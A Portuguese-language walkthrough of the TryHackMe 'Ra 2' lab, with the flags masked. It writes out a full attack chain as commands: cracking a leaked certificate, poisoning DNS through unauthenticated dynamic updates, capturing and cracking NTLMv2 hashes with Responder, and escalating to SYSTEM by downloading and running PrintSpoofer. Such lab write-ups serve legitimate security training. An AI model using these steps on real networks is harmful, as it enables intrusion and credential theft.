# Ra 2

[Abrir a sala no TryHackMe](https://tryhackme.com/room/ra2)

Nesta sequência da Ra, o controlador de domínio expõe um registro DNS informativo, um certificado em backup e um portal de PowerShell. A exploração passa por uma atualização DNS insegura, captura NTLMv2 e abuso de `SeImpersonatePrivilege`. Substitua `<IP>` pelo endereço da sua instância e `<VPN_IP>` pelo IP da interface que recebe conexões da VPN.

## 1. Consultar o DNS

Espere o servidor iniciar completamente. Verifique os serviços e consulte o registro TXT do domínio no próprio DNS da VM:

```bash
nmap -Pn -sT -p 53,80,443,445,5222 <IP>
dig @<IP> windcorp.thm TXT +short
```

O valor TXT é a primeira flag. Ele também indica que o servidor aceita atualizações dinâmicas sem autenticação, informação necessária para a próxima etapa.

## 2. Obter o certificado do serviço

O certificado HTTPS do servidor anuncia `fire.windcorp.thm`, `selfservice.windcorp.thm` e `selfservice.dev.windcorp.thm`. O último nome contém um diretório `/backup/` com `cert.pfx`. Faça a requisição usando o nome virtual correto:

```bash
curl -sk --resolve selfservice.dev.windcorp.thm:443:<IP> \
  https://selfservice.dev.windcorp.thm/backup/ 
curl -sk --resolve selfservice.dev.windcorp.thm:443:<IP> \
  -o cert.pfx https://selfservice.dev.windcorp.thm/backup/cert.pfx
```

O PFX é protegido por senha. Converta-o para o formato do John e teste uma lista de palavras:

```bash
pfx2john cert.pfx > cert.hash
john cert.hash --wordlist=/usr/share/wordlists/rockyou.txt
```

Extraia o certificado e a chave privada com a senha encontrada:

```bash
openssl pkcs12 -in cert.pfx -clcerts -nokeys \
  -out cert.pem -passin pass:'<SENHA_PFX>'
openssl pkcs12 -in cert.pfx -nocerts -nodes \
  -out key.pem -passin pass:'<SENHA_PFX>'
```

## 3. Atualizar o DNS e capturar NTLMv2

Consulte a entrada original antes de alterá-la:

```bash
dig @<IP> selfservice.windcorp.thm A +noall +answer
```

Configure temporariamente o `Responder.conf` para apontar `SSLCert` e `SSLKey` para os arquivos extraídos. Nas instalações Kali, esse arquivo costuma ficar em `/etc/responder/Responder.conf`; as opções ficam perto do final. A interface escolhida deve ter `<VPN_IP>` e ser acessível pela VM. No nosso ambiente, isso exigiu conectar a VPN diretamente na Kali durante a captura; depois desconectamos essa conexão para voltar a usar a VPN do Windows.

```bash
sudo cp cert.pem key.pem /usr/share/responder/certs/
sudo cp /etc/responder/Responder.conf /tmp/ra2-Responder.conf.original
sudo nano /etc/responder/Responder.conf
```

```ini
HTTPS = On
SSLCert = certs/cert.pem
SSLKey = certs/key.pem
```

Execute o Responder e, em outro terminal, envie uma atualização dinâmica ao DNS do alvo:

```bash
sudo responder -I tun0
```

```text
server <IP>
zone windcorp.thm.
update delete selfservice.windcorp.thm.
update add selfservice.windcorp.thm. 60 A <VPN_IP>
send
```

Salve as linhas como `alterar-dns.txt` e rode `nsupdate -v alterar-dns.txt`. Confirme com `dig` que a entrada passou a apontar para `<VPN_IP>`. O serviço acessa o domínio e o Responder registra a autenticação NTLMv2 de `edwardle`. A captura aparece em `/usr/share/responder/logs/HTTP-NTLMv2-<IP>.txt`.

Restaure o DNS logo após capturar o hash. Na nossa instância, a entrada original era um CNAME para `fire.windcorp.thm`:

```text
server <IP>
zone windcorp.thm.
update delete selfservice.windcorp.thm.
update add selfservice.windcorp.thm. 3600 CNAME fire.windcorp.thm.
send
```

Execute `nsupdate -v restaurar-dns.txt` com essas linhas e restaure também `/etc/responder/Responder.conf` a partir da cópia feita antes da captura.

Quebre o hash e valide o acesso obtido:

```bash
john /usr/share/responder/logs/HTTP-NTLMv2-<IP>.txt \
  --wordlist=/usr/share/wordlists/rockyou.txt --format=netntlmv2
netexec smb <IP> -d windcorp.thm -u edwardle -p '<SENHA_ENCONTRADA>' --shares
```

## 4. Ler a segunda flag

O compartilhamento `Users` permite à conta `edwardle` ler o seu próprio perfil:

```bash
smbclient //<IP>/Users -U 'windcorp/edwardle%<SENHA_ENCONTRADA>'
```

Entre em `edwardle.WINDCORP/Desktop` e leia `Flag 2.txt`. O mesmo arquivo também pode ser consultado pelo portal PowerShell em `https://fire.windcorp.thm/powershell/`, usando `windcorp\edwardle` e `fire.windcorp.thm` como computador de destino.

## 5. Abusar de `SeImpersonatePrivilege`

No portal PowerShell, verifique o privilégio:

```powershell
whoami /priv
```

`SeImpersonatePrivilege` aparece como `Enabled`. O [PrintSpoofer do autor original](https://github.com/itm4n/PrintSpoofer/releases/tag/v1.0) consegue usar o serviço de impressão para iniciar um comando com token SYSTEM. Baixe `PrintSpoofer64.exe` na sua Kali. O [script de sessão PSWA desta resolução](scripts/ra2_pswa.py) envia o binário em blocos de Base64, executa o comando e lê o resultado. Ele abre **uma única sessão** no portal, pois sessões abandonadas podem esgotar o limite da conta.

```bash
sudo apt install python3-requests python3-bs4
sudo sh -c 'printf "<IP> fire.windcorp.thm\n" >> /etc/hosts'
curl -LfsS \
  https://github.com/itm4n/PrintSpoofer/releases/download/v1.0/PrintSpoofer64.exe \
  -o PrintSpoofer64.exe
python3 scripts/ra2_pswa.py PrintSpoofer64.exe
```

O script pede a senha de `edwardle` sem mostrá-la no terminal. O comando elevado copia os arquivos de texto do Desktop do administrador para o Desktop de `edwardle`; no final, a flag também pode ser lida com `smbclient` em `edwardle.WINDCORP/Desktop/Flag 3.txt`.

## Perguntas e respostas mascaradas

| Tarefa | # | Pergunta | Resposta mascarada |
| --- | --- | --- | --- |
| 1 | 1 | Flag 1 | `THM{All...}` |
| 1 | 2 | Flag 2 | `THM{8a1...}` |
| 1 | 3 | Flag 3 | `THM{9a8...}` |

## Arquivos auxiliares

- [ra2_pswa.py](scripts/ra2_pswa.py) - Reproduz as requisições ao PowerShell Web Access.
